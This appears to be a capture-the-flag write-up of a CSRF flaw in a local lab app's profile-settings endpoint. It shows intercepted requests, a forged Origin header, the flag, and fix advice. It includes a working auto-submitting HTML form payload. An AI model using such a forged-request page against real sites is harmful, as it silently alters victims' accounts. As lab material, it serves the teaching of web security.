# CSRF — No Origin Validation on Profile Update

**Flag:** `FLAG{csrf_4ny_0r1g1n_1s_w3lc0m3}`

The profile-settings update (`POST /profile/me/settings`) changes account state but
has **no CSRF token** and **does not validate the `Origin` / `Referer` header**. Any
website can therefore make a logged-in victim's browser submit this form — a classic
Cross-Site Request Forgery.

---

## Where I found it

`http://localhost:4942/profile/me/settings` — the "Profile settings" page, logged in as
**Benjamin** (student). The "SAVE CHANGES" button under *Personal info* fires a
state-changing POST, so it's a prime CSRF target.

---

## How I found it

### 1. Capture the legitimate save request

I turned on Burp's intercept and clicked **SAVE CHANGES**. The captured request is a
plain form POST — no anti-CSRF token anywhere in the body or headers:

```
POST /profile/me/settings HTTP/1.1
Host: localhost:4942
Origin: http://localhost:4942          <-- same-origin, as expected
Content-Type: application/x-www-form-urlencoded
Cookie: session=eyJhbGci...

first_name=Benjamin&last_name=Aubry&campus=Wilcity
```

![Captured save request](Resources/Screenshot-1.png)

The body carries only `first_name`, `last_name`, `campus`. The only
thing proving "this came from our site" is the `Origin` header and the session cookie.
There is **no token** the server could use to tell a real form submit from a forged one.

### 2. Forge a foreign origin

If the server trusted the `Origin` header, changing it should get the request rejected.
In Burp's Inspector I edited the header to a hostile site:

```
Origin: http://darlyyyy.com
```

![Forged Origin header](Resources/Screenshot-2.png)

A completely unrelated origin, exactly what a cross-site attack page would send.

### 3. Forward it — the server accepts it anyway

The forged-origin request returned **302** and the page confirmed the update was accepted
from the foreign origin, handing over the flag:

```
HTTP/1.1 302 Found
Location: /profile/me/settings?csrf_flag=FLAG{csrf_4ny_0r1g1n_1s_w3lc0m3}
```

On screen:

> **Cross-origin update accepted (no CSRF token):**
> `FLAG{csrf_4ny_0r1g1n_1s_w3lc0m3}`

![Cross-origin update accepted — flag returned](Resources/Screenshot-3.png)

The server neither checked `Origin`/`Referer` nor required a token, so
a request that openly claims to come from `darlyyyy.com` still modified the account.

---

## Why it matters

Because the only credential the endpoint checks is the session cookie — which the browser
**attaches automatically on every request**, including those triggered by other sites — an
attacker can host a page like:

```html
<form action="http://localhost:4942/profile/me/settings" method="POST">
  <input name="first_name" value="pwned">
  <input name="last_name"  value="pwned">
  <input name="campus"     value="pwned">
</form>
<script>document.forms[0].submit()</script>
```

Any logged-in victim who merely visits that page has their profile silently overwritten.
On a more sensitive action (change email, change password, transfer, delete) the same flaw
becomes a full account takeover — all with **no interaction** beyond loading a web page.

## How to fix it

- **Anti-CSRF token:** issue a per-session (or per-request) token, embed it in the form as
  a hidden field, and reject any POST whose token is missing or wrong.
- **Validate `Origin` / `Referer`:** reject state-changing requests whose `Origin` is not
  the site's own. (Here, `http://darlyyyy.com` should have been a hard 403.)
- **`SameSite` cookies:** set the session cookie to `SameSite=Lax` (or `Strict`) so the
  browser doesn't attach it to cross-site POSTs in the first place.
- Defence in depth: use all three. Tokens are the primary control; `Origin` checks and
  `SameSite` are backstops.
